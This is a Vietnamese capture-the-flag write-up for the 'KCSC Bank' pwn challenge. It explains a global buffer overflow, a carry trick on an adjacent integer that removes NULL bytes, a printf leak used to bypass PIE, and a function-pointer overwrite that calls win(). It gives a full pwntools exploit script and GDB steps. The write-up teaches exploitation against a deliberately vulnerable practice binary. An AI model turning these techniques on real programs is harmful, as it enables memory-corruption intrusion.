# WRITEUP – KCSC BANK

**Category:** Pwn  
**Architecture:** x86-64  
**Techniques:** Buffer Overflow, Integer Overflow, Information Leak, PIE Bypass, Function Pointer Overwrite

---

## 1. Tổng quan challenge

Mục tiêu của challenge là khai thác lỗi Buffer Overflow trong chức năng `changeDescription()` để:

1. Ghi dữ liệu vượt khỏi vùng `description`, tác động đến biến `balance`.
2. Lợi dụng hàm `feedback()` để xử lý các byte NULL trong vùng `balance`.
3. Sử dụng `viewDescription()` để leak địa chỉ runtime của `viewBalance`.
4. Tính PIE base từ địa chỉ vừa leak.
5. Ghi đè function pointer `funcViewBalance` bằng địa chỉ hàm `win`.
6. Gọi lại function pointer để chương trình thực thi `win()` và in flag.

Đây không phải bài cần lấy shell. Hàm `win()` sẽ trực tiếp mở file flag và in nội dung.

Các kỹ thuật chính:

- Buffer Overflow trên global variable.
- Integer Overflow thông qua phép `balance += 1`.
- Information Leak bằng `printf("%s", ...)`.
- PIE bypass.
- Function Pointer Overwrite.

---

## 2. Phân tích chương trình

### 2.1. Phân tích cấu trúc dữ liệu global

Trong source code có cấu trúc:

```c
#define MAX_LEN 0x10

struct GlobalState {
    char username[MAX_LEN];
    char password[MAX_LEN];
    char description[MAX_LEN];
    unsigned long long balance;
} state;

void (*funcViewBalance)(void) = NULL;
```

Mỗi trường có kích thước:

| Trường | Kích thước |
|---|---:|
| username | 16 bytes |
| password | 16 bytes |
| description | 16 bytes |
| balance | 8 bytes |

Các địa chỉ symbol trong binary:

```text
state               0x4060
viewBalance         0x1684
win                 0x1790
funcViewBalance     0x4098
```

Từ đó suy ra bố cục vùng nhớ:

```text
Address       Variable
--------------------------------
0x4060        state.username
0x4070        state.password
0x4080        state.description
0x4090        state.balance
0x4098        funcViewBalance
```

Khoảng cách từ `description` đến `funcViewBalance`:

```text
0x4098 - 0x4080 = 0x18 = 24 bytes
```

Đây là offset quan trọng để ghi đè function pointer.

### 2.2. Phân tích hàm changeDescription()

Hàm có logic:

```c
void changeDescription() {
    printf("New Description: ");

    int size = read(0, description, MAX_LEN + 0x10);

    description[size] = '\x00';

    printf("Description updated!\n");
}
```

Phân tích:

```c
read(0, description, MAX_LEN + 0x10);
```

Với `MAX_LEN = 0x10`, chương trình cho phép đọc:

```text
0x10 + 0x10 = 0x20 = 32 bytes
```

Nhưng `description` chỉ có 16 bytes.

Như vậy, chương trình cho phép ghi 32 bytes vào vùng nhớ chỉ có 16 bytes.

Đây là lỗi Buffer Overflow.

Tiếp theo:

```c
description[size] = '\x00';
```

Sau khi đọc dữ liệu, chương trình tự ghi thêm một byte NULL tại vị trí ngay sau dữ liệu vừa nhập.

Ví dụ nếu nhập 23 bytes:

```text
description[0x00] ... description[0x16] = dữ liệu nhập
description[0x17]                     = 0x00
```

Vì `description` chỉ dài 16 bytes nên byte NULL này có thể nằm trong vùng `balance`.

Đây là yếu tố quan trọng ảnh hưởng đến quá trình leak bằng `%s`.

### 2.3. Phân tích hàm feedback()

Hàm `feedback()` có thao tác:

```c
state.balance += 1;
```

Đây là phép cộng 1 trên biến `unsigned long long`, tức phép toán số nguyên 64-bit.

Bản thân hàm này không trực tiếp có lỗi Buffer Overflow. Tuy nhiên, khi kết hợp với dữ liệu mà `changeDescription()` ghi vào `balance`, ta có thể lợi dụng phép cộng để biến các byte `0xff` thành `0x00` và làm byte NULL ở vị trí kế tiếp thành `0x01`.

Đây chính là mấu chốt của kỹ thuật leak trong challenge.

### 2.4. Phân tích viewDescription()

Hàm này in nội dung `description` theo dạng chuỗi.

Về bản chất, khi chương trình sử dụng:

```c
printf("%s", description);
```

`printf` sẽ đọc từ địa chỉ `description` cho đến khi gặp byte NULL (`0x00`).

Vấn đề là `description` chỉ có 16 bytes, nhưng ta muốn đọc tiếp qua vùng `balance` để đến được `funcViewBalance`.

Nếu gặp NULL trong `balance`, việc in chuỗi sẽ dừng lại trước khi đến function pointer.

Vì vậy, ta cần xử lý các byte NULL nằm giữa `description` và `funcViewBalance`.

---

## 3. Ý tưởng khai thác tổng thể

Bố cục vùng nhớ:

```text
description        16 bytes
balance             8 bytes
funcViewBalance     8 bytes
```

Mục tiêu là khiến chương trình in được dữ liệu từ:

```text
description → balance → funcViewBalance
```

Sau đó lấy địa chỉ runtime của `viewBalance`.

Vì binary bật PIE nên địa chỉ hàm thay đổi khi chạy. Ta cần leak một địa chỉ runtime để tính PIE base.

Luồng khai thác:

```text
1. Buffer Overflow:
   Ghi dữ liệu vượt khỏi description, tác động đến balance.

2. Integer Overflow:
   Dùng feedback() để xử lý byte NULL và tạo vùng dữ liệu không chứa NULL.

3. Information Leak:
   Dùng viewDescription() để leak địa chỉ viewBalance.

4. PIE Bypass:
   PIE base = leaked_viewBalance - offset_viewBalance.

5. Function Pointer Overwrite:
   Ghi địa chỉ win vào funcViewBalance.

6. Trigger:
   Chọn chức năng gọi funcViewBalance() để lấy flag.
```

---

## 4. Giai đoạn 1 – Xử lý byte NULL bằng feedback()

Đây là phần quan trọng nhất của challenge.

### 4.1. Tại sao phải xử lý byte NULL?

Giả sử ta nhập 23 byte `0xff` vào `description`.

Vùng nhớ lúc này:

```text
description:
FF FF FF FF FF FF FF FF
FF FF FF FF FF FF FF FF

balance:
FF FF FF FF FF FF FF 00

funcViewBalance:
84 56 55 55 55 55 00 00
```

Đây là ví dụ minh họa khi địa chỉ runtime của `viewBalance` có dạng `0x0000555555555684`.

Ta có:

- `description` chiếm 16 bytes.
- 7 byte `0xff` tiếp theo ghi vào 7 byte đầu của `balance`.
- Byte NULL do chương trình tự thêm nằm ở byte cuối của `balance`.

Nếu gọi `viewDescription()` ngay lúc này, chương trình sẽ in đến byte NULL cuối `balance` rồi dừng.

Nó không thể đọc đến function pointer.

### 4.2. Lợi dụng phép cộng 1

Hàm `feedback()` thực hiện:

```c
state.balance += 1;
```

Ta có 8 byte của `balance`:

```text
FF FF FF FF FF FF FF 00
```

Đây là số nguyên 64-bit được lưu theo little-endian.

Giá trị tương ứng:

```text
0x00FFFFFFFFFFFFFF
```

Sau khi cộng 1:

```text
0x0100000000000000
```

Biểu diễn lại theo little-endian:

```text
00 00 00 00 00 00 00 01
```

Ta thấy:

- 7 byte `0xff` trở thành `0x00`.
- Byte NULL cuối cùng trở thành `0x01`.

Như vậy, ta đã biến byte NULL mà chương trình tự thêm thành `0x01`.

Tuy nhiên, 7 byte phía dưới bây giờ lại là NULL. Ta vẫn chưa thể leak qua vùng `balance`.

Do đó, writeup sử dụng kỹ thuật lặp nhiều lần để dịch chuyển byte `0x01` lên trên.

### 4.3. Tại sao phải giảm số byte nhập qua từng vòng?

Đoạn code:

```python
for i in range(8):
    sla(b'Choice: ', b'3')

    mul = 0x17 - i
    load = flat((p8(0xff)) * mul)

    sa(b'New Description: ', load)

    sla(b'Choice: ', b'4')
    sla(b'Your Feedback: ', b'A')
```

Trong đó:

```python
mul = 0x17 - i
```

Tương đương:

```text
Vòng 1: 23 bytes
Vòng 2: 22 bytes
Vòng 3: 21 bytes
Vòng 4: 20 bytes
Vòng 5: 19 bytes
Vòng 6: 18 bytes
Vòng 7: 17 bytes
Vòng 8: 16 bytes
```

Mỗi vòng thực hiện hai thao tác:

1. Ghi các byte `0xff` vào đầu vùng `description` và một phần `balance`. Chương trình tự ghi NULL ngay sau dữ liệu.
2. Gọi `feedback()` để cộng 1 vào toàn bộ biến `balance`.

Điểm quan trọng: mỗi vòng chỉ ghi đè phần đầu của `balance`, không ghi đè những byte cao hơn đã được xử lý ở vòng trước.

### 4.4. Theo dõi từng vòng bằng bảng

Để dễ hiểu, ta chỉ xét 8 byte của `balance`.

Các byte được hiển thị theo thứ tự địa chỉ tăng dần, tức little-endian.

| Thời điểm | Nội dung trước feedback | Sau feedback |
|---|---|---|
| Vòng 1 | `FF FF FF FF FF FF FF 00` | `00 00 00 00 00 00 00 01` |
| Vòng 2 | `FF FF FF FF FF FF 00 01` | `00 00 00 00 00 00 01 01` |
| Vòng 3 | `FF FF FF FF FF 00 01 01` | `00 00 00 00 00 01 01 01` |
| Vòng 4 | `FF FF FF FF 00 01 01 01` | `00 00 00 00 01 01 01 01` |
| Vòng 5 | `FF FF FF 00 01 01 01 01` | `00 00 00 01 01 01 01 01` |
| Vòng 6 | `FF FF 00 01 01 01 01 01` | `00 00 01 01 01 01 01 01` |
| Vòng 7 | `FF 00 01 01 01 01 01 01` | `00 01 01 01 01 01 01 01` |
| Vòng 8 | `00 01 01 01 01 01 01 01` | `01 01 01 01 01 01 01 01` |

Sau 8 vòng:

```text
balance:

01 01 01 01 01 01 01 01
```

Không còn byte NULL trong `balance`.

Đây chính là mục đích của vòng lặp.

Ta không sử dụng `feedback()` để ghi đè function pointer. Ta chỉ lợi dụng phép cộng 1 để biến vùng `balance` thành vùng dữ liệu không chứa NULL, qua đó cho phép `%s` tiếp tục đọc đến `funcViewBalance`.

Lưu ý: phép cộng này chỉ tác động trong phạm vi 64-bit của `balance`. Carry không tràn sang `funcViewBalance`.

---

## 5. Giai đoạn 2 – Leak địa chỉ viewBalance

Sau khi xử lý xong `balance`, ta gọi chức năng `viewDescription()`.

Bố cục vùng nhớ lúc này:

```text
description:
FF FF FF FF FF FF FF FF
FF FF FF FF FF FF FF FF

balance:
01 01 01 01 01 01 01 01

funcViewBalance:
84 56 55 55 55 55 00 00
```

Giả sử function pointer đang trỏ đến:

```text
0x0000555555555684
```

Do máy sử dụng little-endian nên dữ liệu trong bộ nhớ là:

```text
84 56 55 55 55 55 00 00
```

Khi `printf("%s", description)` chạy:

1. In 16 byte của `description`.
2. Tiếp tục in 8 byte của `balance`.
3. Tiếp tục in các byte của `funcViewBalance`.
4. Dừng tại byte NULL đầu tiên.

Vì vậy, ta leak được 6 byte thấp của function pointer.

### 5.1. Tại sao leak được 6 byte?

Địa chỉ runtime ví dụ:

```text
0x0000555555555684
```

Dữ liệu trong bộ nhớ:

```text
84 56 55 55 55 55 00 00
```

`printf("%s")` chỉ in đến byte NULL đầu tiên, nên ta lấy được:

```text
84 56 55 55 55 55
```

Ta có thể bổ sung hai byte NULL phía sau để chuyển thành số nguyên 64-bit:

```python
leak = u64(leaked_bytes.ljust(8, b'\x00'))
```

Ví dụ:

```python
leak = u64(b'\x84\x56\x55\x55\x55\x55'.ljust(8, b'\x00'))
```

Kết quả:

```text
0x555555555684
```

Đây là địa chỉ runtime của `viewBalance`.

---

## 6. Giai đoạn 3 – Tính PIE base

Binary bật PIE nên địa chỉ của hàm khi chạy sẽ thay đổi.

Nhưng offset của hàm trong file ELF vẫn cố định.

Ta đã biết:

```text
viewBalance offset = 0x1684
```

Sau khi leak được địa chỉ runtime:

```text
viewBalance runtime = 0x555555555684
```

Công thức:

```text
PIE base = leaked_address - function_offset
```

Thay số:

```text
PIE base = 0x555555555684 - 0x1684
         = 0x555555554000
```

Để lấy offset trong pwntools:

```python
exe.sym['viewBalance']
```

Hoặc:

```bash
readelf -s ./bank | grep viewBalance
```

Trong exploit:

```python
pie_base = leak - exe.sym['viewBalance']
```

### 6.1. Tính địa chỉ win

Ta đã biết:

```text
win offset = 0x1790
```

Địa chỉ runtime của `win`:

```text
win_addr = PIE base + win offset
```

Trong pwntools:

```python
win_addr = pie_base + exe.sym['win']
```

Ví dụ:

```text
PIE base = 0x555555554000
win offset = 0x1790

win_addr = 0x555555555790
```

Chú ý: không lấy địa chỉ leak trừ offset của `win`, vì địa chỉ ta leak được là `viewBalance`, không phải `win`.

---

## 7. Giai đoạn 4 – Ghi đè funcViewBalance

Ta quay lại bố cục vùng nhớ:

```text
description       16 bytes
balance            8 bytes
funcViewBalance    8 bytes
```

Khoảng cách từ đầu `description` đến `funcViewBalance`:

```text
16 + 8 = 24 bytes = 0x18
```

Payload cần có:

```python
payload = b'A' * 24 + p64(win_addr)
```

Giải thích:

| Thành phần | Kích thước | Mục đích |
|---|---:|---|
| `b'A' * 24` | 24 bytes | Đi qua `description` và `balance` |
| `p64(win_addr)` | 8 bytes | Ghi địa chỉ `win` vào function pointer |
| Tổng | 32 bytes | Đúng giới hạn `read()` |

Sơ đồ sau khi ghi:

```text
description:
41 41 41 41 41 41 41 41
41 41 41 41 41 41 41 41

balance:
41 41 41 41 41 41 41 41

funcViewBalance:
[địa chỉ win – 8 bytes]
```

Sau đó chương trình thực hiện:

```c
description[size] = '\x00';
```

Vì ta gửi đúng 32 bytes nên `size = 32`, chương trình ghi NULL tại:

```text
description[32]
```

Vị trí này nằm sau 8 byte function pointer, không làm thay đổi địa chỉ `win` vừa ghi.

Đây là lý do payload cần gửi đủ 32 bytes.

---

## 8. Giai đoạn 5 – Trigger win()

Trong `main()` có đoạn gọi function pointer khi chọn chức năng xem balance:

```c
case 1:
    funcViewBalance();
    break;
```

Ban đầu:

```text
funcViewBalance → viewBalance
```

Sau khi khai thác:

```text
funcViewBalance → win
```

Khi chọn chức năng 1, chương trình thực hiện:

```c
funcViewBalance();
```

Tức là thực tế sẽ gọi:

```c
win();
```

Hàm `win()` mở file flag và in nội dung:

```c
void win() {
    char flag[512];

    FILE *f = fopen("/flag.txt", "r");

    fgets(flag, sizeof(flag), f);

    printf("Congratulations! Here is your flag: %s\n", flag);
}
```

Như vậy, ta đã hoàn thành challenge.

---

## 9. Exploit script hoàn chỉnh

Đây là bản script theo logic khai thác vừa phân tích. Các prompt menu cần khớp với output thực tế của binary.

```python
#!/usr/bin/env python3
from pwn import *

exe = ELF('./bank', checksec=False)
context.binary = exe
context.log_level = 'debug'

# p = process('./bank')
# p = remote('HOST', PORT)

p = process('./bank')

def sla(a, b):
    p.sendlineafter(a, b)

def sa(a, b):
    p.sendafter(a, b)


# =====================================
# 1. Loại bỏ NULL trong balance
# =====================================

for i in range(8):
    sla(b'Choice: ', b'3')

    mul = 0x17 - i
    payload = b'\xff' * mul

    sa(b'New Description: ', payload)

    sla(b'Choice: ', b'4')
    sla(b'Your Feedback: ', b'A')


# =====================================
# 2. Leak địa chỉ viewBalance
# =====================================

sla(b'Choice: ', b'2')

# Điều chỉnh theo output thực tế của binary.
data = p.recvline()

log.info(f'Description output: {data!r}')

# Giả định dòng nhận được kết thúc ngay sau 6 byte leak.
leaked_bytes = data[-7:-1]

leak = u64(leaked_bytes.ljust(8, b'\x00'))

log.success(f'viewBalance leak: {hex(leak)}')


# =====================================
# 3. Tính PIE base và win address
# =====================================

pie_base = leak - exe.sym['viewBalance']

exe.address = pie_base

win_addr = exe.sym['win']

log.success(f'PIE base: {hex(pie_base)}')
log.success(f'win address: {hex(win_addr)}')


# =====================================
# 4. Overwrite funcViewBalance
# =====================================

sla(b'Choice: ', b'3')

payload = b'A' * 24 + p64(win_addr)

assert len(payload) == 32

sa(b'New Description: ', payload)


# =====================================
# 5. Trigger win
# =====================================

sla(b'Choice: ', b'1')

p.interactive()
```

Lưu ý: phần parser leak `data[-7:-1]` phụ thuộc chính xác vào output của `viewDescription()`. Cần kiểm tra output thực tế để chắc chắn lấy đúng 6 byte địa chỉ, không nên mặc định parser này đúng với mọi phiên bản binary.

---

## 10. Debug thực chiến bằng GDB / pwndbg

### 10.1. Kiểm tra bố cục vùng nhớ

Khởi động:

```bash
gdb ./bank
```

Trong GDB:

```gdb
set disassembly-flavor intel
set pagination off
```

Kiểm tra địa chỉ:

```gdb
p &state
p &state.description
p &state.balance
p &funcViewBalance
p viewBalance
p win
```

Kiểm tra symbol và offset:

```bash
readelf -s ./bank | grep -E 'viewBalance|win|funcViewBalance|state'
```

Hoặc dùng pwntools:

```python
print(hex(exe.sym['viewBalance']))
print(hex(exe.sym['win']))
print(hex(exe.sym['funcViewBalance']))
print(hex(exe.sym['state']))
```

### 10.2. Đặt breakpoint tại changeDescription

```gdb
b changeDescription
run
```

Sau khi chương trình dừng:

```gdb
disassemble changeDescription
```

Tìm lệnh gọi `read`.

Trên x86-64 Linux, trước khi gọi `read(fd, buf, size)`:

| Register | Ý nghĩa |
|---|---|
| rdi | fd |
| rsi | buffer |
| rdx | số byte tối đa |

Kiểm tra:

```gdb
info registers rdi rsi rdx
```

Xem vùng nhớ:

```gdb
x/40bx $rsi
```

Sau khi nhập payload, kiểm tra lại vùng nhớ tại địa chỉ buffer lấy từ `$rsi`.

### 10.3. Quan sát quá trình xử lý NULL

Đặt breakpoint tại `feedback`:

```gdb
b feedback
```

Khi chương trình dừng:

```gdb
p/x state.balance
x/8bx &state.balance
```

Ta muốn quan sát sự thay đổi.

Trước khi gọi `feedback()`:

```text
ff ff ff ff ff ff ff 00
```

Sau khi gọi:

```text
00 00 00 00 00 00 00 01
```

Lệnh tiếp tục:

```gdb
ni
```

Hoặc:

```gdb
continue
```

Lặp lại và theo dõi các byte của `balance`.

Lưu ý:

- `p/x state.balance`: hiển thị giá trị số nguyên.
- `x/8bx &state.balance`: hiển thị từng byte trong bộ nhớ.

Với bài này nên ưu tiên `x/8bx` vì ta đang theo dõi little-endian và carry.

### 10.4. Quan sát leak

Sau khi hoàn tất 8 vòng:

```gdb
x/8bx &state.balance
```

Kết quả mong đợi:

```text
01 01 01 01 01 01 01 01
```

Kiểm tra function pointer:

```gdb
x/gx &funcViewBalance
```

Kiểm tra 40 bytes bắt đầu từ `description`:

```gdb
x/40bx &state.description
```

Ta cần nhìn thấy:

```text
description (16 bytes)
balance     (8 bytes)
function pointer (8 bytes)
```

Sau đó đặt breakpoint tại `viewDescription`:

```gdb
b viewDescription
```

Quan sát luồng thực thi và vùng nhớ được in.

### 10.5. Kiểm tra function pointer sau khi overwrite

Sau khi gửi payload:

```gdb
x/gx &funcViewBalance
```

Địa chỉ hiển thị phải bằng:

```text
pie_base + exe.sym['win']
```

Có thể kiểm tra thêm:

```gdb
x/i *(void **)&funcViewBalance
```

Nếu địa chỉ trỏ đến `win`, ta đã overwrite thành công.

Khi chọn chức năng 1, chương trình phải nhảy vào `win`.

---

## 11. Các kỹ thuật quan trọng cần ghi nhớ

| Kỹ thuật | Dấu hiệu nhận biết | Vai trò trong bài |
|---|---|---|
| Buffer Overflow | `read()` nhận nhiều byte hơn kích thước buffer | Ghi từ `description` sang `balance` và function pointer |
| Integer Overflow | Phép cộng trên biến số nguyên | Dùng `balance += 1` để xử lý các byte |
| Little-endian | Byte thấp nằm ở địa chỉ thấp | Hiểu thứ tự byte khi đọc địa chỉ |
| Information Leak | `printf("%s", buffer)` đọc qua nhiều vùng nhớ | Leak địa chỉ `viewBalance` |
| PIE bypass | Leak địa chỉ runtime của một symbol | Tính PIE base |
| Function Pointer Overwrite | Biến chứa địa chỉ hàm có thể bị ghi đè | Chuyển hướng thực thi sang `win` |

### Những dấu hiệu cần chú ý khi đọc source code

**Dấu hiệu 1: Buffer nhỏ nhưng read lớn**

```c
char description[16];
read(0, description, 32);
```

Đây là dấu hiệu rõ ràng của Buffer Overflow.

**Dấu hiệu 2: Ghi NULL thủ công sau read**

```c
description[size] = '\0';
```

Cần kiểm tra xem `size` có thể vượt quá kích thước buffer hay không và byte NULL có thể rơi vào biến nào.

**Dấu hiệu 3: Chuỗi được in bằng `%s`**

```c
printf("%s", description);
```

Nếu vùng nhớ phía sau không có NULL, chương trình có thể tiếp tục in các dữ liệu kế tiếp.

**Dấu hiệu 4: Biến số nguyên nằm cạnh buffer**

```c
unsigned long long balance;
balance += 1;
```

Nếu Buffer Overflow có thể tác động đến biến này, cần xem phép toán có thể tạo ra hiệu ứng hữu ích nào không.

**Dấu hiệu 5: Function pointer nằm gần vùng có thể ghi đè**

```c
void (*funcViewBalance)(void);
```

Nếu ta ghi được địa chỉ tùy ý vào biến này, có thể chuyển hướng luồng thực thi mà không cần ghi đè return address.

---

## 12. Các lệnh pwndbg nên nhớ

| Lệnh | Tác dụng |
|---|---|
| `checksec` | Kiểm tra các cơ chế bảo vệ |
| `info functions` | Liệt kê các hàm |
| `disassemble function_name` | Xem assembly của hàm |
| `b function_name` | Đặt breakpoint |
| `info registers` | Xem register |
| `x/40bx ADDRESS` | Xem 40 byte dưới dạng hex |
| `x/8gx ADDRESS` | Xem 8 giá trị 8-byte |
| `x/s ADDRESS` | Xem dữ liệu dưới dạng chuỗi |
| `p/x VARIABLE` | In biến dưới dạng hex |
| `ni` | Thực thi một lệnh, không đi vào hàm |
| `si` | Thực thi một lệnh, đi vào hàm |
| `telescope ADDRESS` | Xem vùng nhớ theo dạng con trỏ |
| `vmmap` | Xem memory mapping |
| `piebase` | Xem PIE base trong pwndbg khi có đủ thông tin |
| `vmmap libc` | Kiểm tra vùng mapping libc |

---

## 13. Tổng kết tư duy giải bài

Điểm khó của challenge không nằm ở việc ghi đè 24 bytes để đến function pointer. Phần đó khá trực tiếp.

Điểm quan trọng nằm ở việc hiểu vì sao phải gọi `feedback()` nhiều lần.

Tóm tắt:

1. `changeDescription()` cho phép ghi 32 bytes vào buffer 16 bytes.
2. Byte NULL do chương trình thêm vào có thể nằm trong `balance`.
3. Khi `viewDescription()` in bằng `%s`, byte NULL sẽ khiến quá trình leak dừng lại.
4. `feedback()` tăng `balance` thêm 1.
5. Ghi `0xff` rồi cộng 1 sẽ tạo hiệu ứng carry, chuyển các byte `0xff` thành `0x00` và byte NULL kế tiếp thành `0x01`.
6. Giảm số byte ghi qua từng vòng giúp giữ lại các byte đã được xử lý ở vòng trước.
7. Sau 8 vòng, toàn bộ 8 byte của `balance` đều là `0x01`.
8. `viewDescription()` tiếp tục in qua `balance` và leak được địa chỉ `viewBalance`.
9. Trừ offset `viewBalance` để tính PIE base.
10. Ghi `p64(win_addr)` vào function pointer bằng payload 32 bytes.
11. Chọn chức năng gọi `funcViewBalance()` để chương trình thực thi `win()` và in flag.

**Bài học quan trọng nhất:**

Khi gặp một lỗi Buffer Overflow, đừng chỉ nhìn xem có thể ghi đè return address hay không. Hãy kiểm tra cả các biến global nằm cạnh buffer, các phép toán trên chúng, và những hàm có thể giúp biến đổi dữ liệu trong bộ nhớ.

Đôi khi một hàm tưởng như bình thường như `feedback()` lại chính là mắt xích quan trọng để tạo ra một primitive leak.

**Kỹ thuật tổng quát của challenge:**

```text
Global Buffer Overflow
        ↓
Integer Overflow / Carry Manipulation
        ↓
Null-byte Removal
        ↓
String-based Information Leak
        ↓
PIE Base Calculation
        ↓
Function Pointer Overwrite
        ↓
Call win()
```
